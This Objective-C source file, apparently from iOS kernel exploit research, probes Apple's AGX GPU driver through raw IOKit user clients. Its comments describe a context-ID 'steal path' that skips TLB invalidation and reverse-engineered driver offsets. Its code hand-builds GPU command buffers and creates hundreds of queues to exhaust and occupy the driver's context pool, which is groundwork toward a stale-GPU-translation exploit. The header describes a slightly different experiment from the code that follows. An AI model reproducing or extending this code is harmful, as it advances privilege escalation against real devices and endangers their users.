// signal_steal — Path B decisive experiment using a PROVEN-CLEAN GPU command.
//
// Why this probe exists:
//   Session 15 proved (offline, byte-level) that the steal path
//   ep11 REMOVE_CTX_ID -> ep10 SET_CTX_ID issues ZERO GMMU TLB invalidation.
//   The remaining gap was "we need a GPU access that actually EXECUTES on a raw
//   connection". Metal AGXCL replay is dead (private rid tables). BUT Session 8/9
//   already proved a hand-built type 1 SignalEvent DOES execute on a raw connection
//   (MTLSharedEvent.signaledValue reached 42/777/888). That command touches no
//   Metal rid at all — it is the clean executable primitive we needed.
//
// Design:
//   Each of 64 raw connections submits ONE SignalEvent (clean, no fault expected).
//   Each connection owns its own MTLSharedEvent, so success is directly observable
//   from userspace via signaledValue — no syslog, no KRW, no GPU fault needed.
//
//   Two phases:
//     P1 (control): 1 connection, SignalEvent -> expect signaled + recoveryCount delta 0.
//     P2 (steal)  : 63 connections each SignalEvent (clean occupancy, refcount drops
//                   on completion instead of via GPU restart), then the 64th (thief)
//                   SignalEvent. Compare:
//                     - does the 64th still signal?  (steal happened, still functional)
//                     - recoveryCount delta         (clean vs fault occupancy)
//                     - victim's event still usable afterwards?
//
//   This replaces O1's 63 GPU restarts with 63 CLEAN completions, which preserves
//   GMMU/TLB state — exactly what the stale-translation hypothesis needs.
//
// Hard constraints: pure userspace, no KRW, never resubmit a victim GART,
// background queue + _exit(0), device stays 24A437.

#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <mach/mach.h>
#include <time.h>

static double nowUs(void){ struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); return ts.tv_sec*1e6+ts.tv_nsec/1e3; }

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

// Userspace GPU-restart oracle (works over network pairing, unlike idevicesyslog).
static uint64_t readRecoveryCount(void) {
    io_service_t acc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!acc) return UINT64_MAX;
    uint64_t val = UINT64_MAX;
    CFTypeRef v = IORegistryEntryCreateCFProperty(acc, CFSTR("PerformanceStatistics"), kCFAllocatorDefault, 0);
    if (v) {
        NSDictionary* d = (__bridge_transfer NSDictionary*)v;
        NSNumber* n = d[@"recoveryCount"];
        if (n) val = n.unsignedLongLongValue;
    }
    IOObjectRelease(acc);
    return val;
}

struct RawConn {
    io_connect_t c;
    uint64_t qid;
    uint32_t ridA, ridB;
    uint64_t vaA, vaB;
};

static int openRaw(io_service_t svc, RawConn* rc) {
    memset(rc, 0, sizeof(*rc));
    if (IOServiceOpen(svc, mach_task_self(), 1, &rc->c) != KERN_SUCCESS) return -1;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(rc->c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    rc->qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(rc->c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {rc->qid, nqId};
    IOConnectCallMethod(rc->c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    rc->vaA = *(uint64_t*)oA; rc->ridA = *(uint32_t*)(oA + 12);
    rc->vaB = *(uint64_t*)oB; rc->ridB = *(uint32_t*)(oB + 12);
    return 0;
}

// PROVEN recipe (Session 8/9): type 1 segment directory + 24-byte SignalEvent.
//   shA: {u32 op=3, u32 size=0x18, u32 eventPort, pad, u64 value}
//   shB: {+8 count=1, +0xc ctrl=0xc0000001, +0x10 start=0, +0x14 end=0x18}
static uint64_t submitSignal(RawConn* rc, uint32_t evPort, uint64_t value) {
    memset((void*)rc->vaA, 0, 0x1000);
    memset((void*)rc->vaB, 0, 0x1000);
    uint8_t* a = (uint8_t*)rc->vaA;
    *(uint32_t*)(a + 0)  = 3;
    *(uint32_t*)(a + 4)  = 0x18;
    *(uint32_t*)(a + 8)  = evPort;
    *(uint64_t*)(a + 16) = value;
    uint8_t* b = (uint8_t*)rc->vaB;
    *(uint32_t*)(b + 8)    = 1;
    *(uint32_t*)(b + 12)   = 0xc0000001;
    *(uint32_t*)(b + 0x10) = 0;
    *(uint32_t*)(b + 0x14) = 0x18;
    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = rc->ridA; *(uint32_t*)(rec + 4) = rc->ridB;
    uint64_t si[4] = {rc->qid, 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;
    IOConnectCallMethod(rc->c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    return so[0];
}


// First-principles reframe (Session 19):
//   Occupancy comes from DESCRIPTOR/QUEUE creation + pool_alloc.
//   Cleanliness comes from the COMMAND CONTENT being valid.
//   These are ORTHOGONAL. The A15 event-wait command was only a CARRIER whose
//   virtue was "completion controlled from userspace" — not the number 65540.
//
//   Offline evidence on G18P: the pool_alloc caller 0x84cc1f8 takes its type
//   argument from obj+0x984 (a QUEUE-TYPE index used to index device+0x11790),
//   and obj has +0xb88/+0xc10/+0xc5c fields => obj is a COMMAND QUEUE, not a
//   per-command descriptor. The gate obj+0x1d9 is a capability bit copied at
//   queue creation from another object's +0x25d. It writes the ctx to obj+0x154.
//   AGXBlockFence (0x84eabd8 / 0x84ead00) READS +0x154 but never allocates it.
//
//   => Session 16's "SignalEvent does not occupy a slot" was measured on the
//      WRONG function (the fence prepare). The slot is a QUEUE-level resource
//      allocated on the submit path, independent of command content.
//
//   Therefore: N queues, each submitting ONE proven-clean SignalEvent, should
//   occupy N slots with zero GPU restarts. No wait command needed at all.
//
// Test:
//   A) 1 queue, 1 SignalEvent  -> baseline (clean, and does it allocate?)
//   B) N queues on ONE connection, each 1 SignalEvent -> queue-level occupancy
//   C) N connections x 1 queue each, 1 SignalEvent    -> connection-level
//   Verdict signals: recoveryCount delta (must be 0), signaledValue (must
//   advance), and submit latency (first-submit-on-a-fresh-queue should be
//   measurably slower if it allocates a ctx; later ones fast).

static void run(void) {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    lf = fopen([[docs stringByAppendingPathComponent:@"qoccupy.log"] UTF8String], "w");
    logline("QOCCUPY begin — queue-level occupancy with proven-clean SignalEvent\n");
    id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!dev || !svc) { logline("setup fail\n"); fclose(lf); _exit(1); }
    uint64_t r0 = readRecoveryCount();
    logline("recovery baseline=%llu\n", (unsigned long long)r0);

    // ---- A: baseline single queue, single SignalEvent ----
    RawConn base;
    if (openRaw(svc, &base) != 0) { logline("A openRaw fail\n"); fclose(lf); _exit(1); }
    id<MTLSharedEvent> evA = [dev newSharedEvent];
    uint32_t pA = *(uint32_t*)((char*)(__bridge void*)evA + 8);
    uint64_t a0 = readRecoveryCount();
    double tA0 = nowUs();
    uint64_t stA = submitSignal(&base, pA, 1001);
    double latA = nowUs() - tA0;
    int sigA = 0;
    for (int i=0;i<40;i++){ usleep(10000); if (evA.signaledValue>=1001){sigA=1;break;} }
    uint64_t a1 = readRecoveryCount();
    logline("A single: status=%llu lat=%.1fus signaled=%d value=%llu recDelta=%lld\n",
            (unsigned long long)stA, latA, sigA, (unsigned long long)evA.signaledValue, (long long)(a1-a0));
    if (!sigA) { logline("A FAILED — baseline SignalEvent not clean/executable. Abort.\n"); fclose(lf); _exit(2); }

    // second submit on the SAME queue: if ctx alloc is once-per-queue, this is faster
    double tA2 = nowUs();
    uint64_t stA2 = submitSignal(&base, pA, 1002);
    double latA2 = nowUs() - tA2;
    int sigA2=0; for(int i=0;i<40;i++){usleep(10000); if(evA.signaledValue>=1002){sigA2=1;break;}}
    logline("A same-queue 2nd: status=%llu lat=%.1fus signaled=%d  (1st=%.1fus)\n",
            (unsigned long long)stA2, latA2, sigA2, latA);

    // ---- B: many QUEUES on one connection ----
    const int NQ = 64;
    static id<MTLSharedEvent> evB[NQ];
    uint64_t b0 = readRecoveryCount();
    int okB=0, sigB=0; double firstLat[NQ]; double secondLat[NQ];
    for (int j=0;j<NQ;j++) {
        // create a NEW queue on the SAME connection, reusing shmem
        uint8_t qIn[0x410]={0}, qOut[16]={0}; size_t qSz=16;
        kern_return_t kq = IOConnectCallMethod(base.c, 6, NULL,0, qIn,0x410, NULL,NULL, qOut,&qSz);
        uint64_t qid = *(uint64_t*)qOut;
        uint64_t nsIn[2]={0x100,0x28}; uint8_t nOut[16]={0}; size_t nSz=16;
        IOConnectCallMethod(base.c, 14, nsIn,2, NULL,0, NULL,NULL, nOut,&nSz);
        uint64_t nqid = *(uint32_t*)(nOut+8);
        uint64_t bIn[2]={qid,nqid};
        IOConnectCallMethod(base.c, 24, bIn,2, NULL,0, NULL,NULL, NULL,NULL);
        if (kq!=KERN_SUCCESS || qid==0) { logline("B j=%d queue create kr=%#x qid=%llu\n",j,kq,(unsigned long long)qid); continue; }
        evB[j] = [dev newSharedEvent];
        uint32_t p = *(uint32_t*)((char*)(__bridge void*)evB[j] + 8);
        // submit on this NEW queue (first submit -> should allocate ctx)
        RawConn tmp = base; tmp.qid = qid;
        double t0=nowUs();
        uint64_t st = submitSignal(&tmp, p, 2000+j);
        firstLat[j]=nowUs()-t0;
        if (st==0) okB++;
        // second submit on same new queue
        double t2=nowUs();
        submitSignal(&tmp, p, 3000+j);
        secondLat[j]=nowUs()-t2;
    }
    // poll all
    for (int j=0;j<NQ;j++) if (evB[j] && evB[j].signaledValue>=3000+j) sigB++;
    uint64_t b1 = readRecoveryCount();
    double fmin=1e18,fmax=0,fsum=0,smin=1e18,smax=0,ssum=0; int cnt=0;
    for (int j=0;j<NQ;j++){ if(firstLat[j]<=0) continue; cnt++;
        if(firstLat[j]<fmin)fmin=firstLat[j]; if(firstLat[j]>fmax)fmax=firstLat[j]; fsum+=firstLat[j];
        if(secondLat[j]<smin)smin=secondLat[j]; if(secondLat[j]>smax)smax=secondLat[j]; ssum+=secondLat[j]; }
    logline("B %d NEW QUEUES on 1 conn: status0=%d/%d signaled=%d/%d recDelta=%lld\n",
            NQ, okB, NQ, sigB, NQ, (long long)(b1-b0));
    if(cnt) logline("B latency FIRST submit: n=%d min=%.1f max=%.1f avg=%.1fus | SECOND: min=%.1f max=%.1f avg=%.1fus\n",
            cnt,fmin,fmax,fsum/cnt,smin,smax,ssum/cnt);

    // ---- C: many connections, one queue each ----
    const int NC=64;
    static RawConn cs[NC]; static id<MTLSharedEvent> evC[NC];
    uint64_t c0=readRecoveryCount();
    int opened=0, okC=0, sigC=0; double latC[NC];
    for(int j=0;j<NC;j++){
        if(openRaw(svc,&cs[j])!=0) continue;
        evC[j]=[dev newSharedEvent];
        uint32_t p=*(uint32_t*)((char*)(__bridge void*)evC[j]+8);
        double t0=nowUs();
        uint64_t st=submitSignal(&cs[j],p,4000+j);
        latC[j]=nowUs()-t0;
        if(st==0) okC++;
        opened++;
    }
    for(int j=0;j<NC;j++) if(evC[j] && evC[j].signaledValue>=4000+j) sigC++;
    uint64_t c1=readRecoveryCount();
    double cmn=1e18,cmx=0,csm=0; int cc=0;
    for(int j=0;j<NC;j++){ if(latC[j]<=0)continue; cc++; if(latC[j]<cmn)cmn=latC[j]; if(latC[j]>cmx)cmx=latC[j]; csm+=latC[j]; }
    logline("C %d CONNS x1 queue: opened=%d status0=%d signaled=%d recDelta=%lld\n",
            NC,opened,okC,sigC,(long long)(c1-c0));
    if(cc) logline("C latency: n=%d min=%.1f max=%.1f avg=%.1fus\n",cc,cmn,cmx,csm/cc);

    // ---- D: push past the pool capacity to PROVE real occupancy ----
    // pool_alloc returns -1 and sets pool+0x1c=1 when the free stack is empty
    // (0x8508088). The caller stores it into queue+0x154 and branches on
    // cmn w0,#1. So if queues really consume slots, enough queues MUST fail.
    // If 512 queues all succeed with zero restarts, occupancy is NOT proven.
    const int ND = 512;
    uint64_t d0 = readRecoveryCount();
    int okD=0, failD=0, firstFail=-1; double latD[ND];
    static id<MTLSharedEvent> evD[ND];
    for (int j=0;j<ND;j++) {
        uint8_t qIn[0x410]={0}, qOut[16]={0}; size_t qSz=16;
        kern_return_t kq=IOConnectCallMethod(base.c,6,NULL,0,qIn,0x410,NULL,NULL,qOut,&qSz);
        uint64_t qid=*(uint64_t*)qOut;
        if(kq!=KERN_SUCCESS||qid==0){ if(firstFail<0)firstFail=j; failD++; continue; }
        uint64_t nsIn[2]={0x100,0x28}; uint8_t nOut[16]={0}; size_t nSz=16;
        IOConnectCallMethod(base.c,14,nsIn,2,NULL,0,NULL,NULL,nOut,&nSz);
        uint64_t nqid=*(uint32_t*)(nOut+8);
        uint64_t bIn[2]={qid,nqid};
        IOConnectCallMethod(base.c,24,bIn,2,NULL,0,NULL,NULL,NULL,NULL);
        evD[j]=[dev newSharedEvent];
        uint32_t p=*(uint32_t*)((char*)(__bridge void*)evD[j]+8);
        RawConn tmp=base; tmp.qid=qid;
        double t0=nowUs();
        uint64_t st=submitSignal(&tmp,p,5000+j);
        latD[j]=nowUs()-t0;
        if(st==0) okD++; else { failD++; if(firstFail<0){firstFail=j; logline("D first NONZERO status at j=%d st=%llu lat=%.1fus\n",j,(unsigned long long)st,latD[j]);} }
        if((j%64)==0) usleep(3000);
    }
    int sigD=0; for(int j=0;j<ND;j++) if(evD[j]&&evD[j].signaledValue>=5000+j) sigD++;
    uint64_t d1=readRecoveryCount();
    double dmn=1e18,dmx=0,dsm=0; int dc=0;
    for(int j=0;j<ND;j++){ if(latD[j]<=0)continue; dc++; if(latD[j]<dmn)dmn=latD[j]; if(latD[j]>dmx)dmx=latD[j]; dsm+=latD[j]; }
    logline("D %d queues: status0=%d fail=%d signaled=%d firstFail=%d recDelta=%lld\n",
            ND,okD,failD,sigD,firstFail,(long long)(d1-d0));
    if(dc) logline("D latency n=%d min=%.1f max=%.1f avg=%.1fus\n",dc,dmn,dmx,dsm/dc);
    logline("D VERDICT: %s\n", (failD>0)?"slots ARE a finite resource -> occupancy PROVEN"
            :"no failure at 512 queues -> occupancy NOT yet proven");

    uint64_t rZ=readRecoveryCount();
    logline("FINAL recovery=%llu totalDelta=%lld\n",(unsigned long long)rZ,(long long)(rZ-r0));
    logline("QOCCUPY done\n");
    fclose(lf); _exit(0);
}
int main(void){ @autoreleasepool { dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED,0), ^{ run(); }); dispatch_main(); } return 0; }
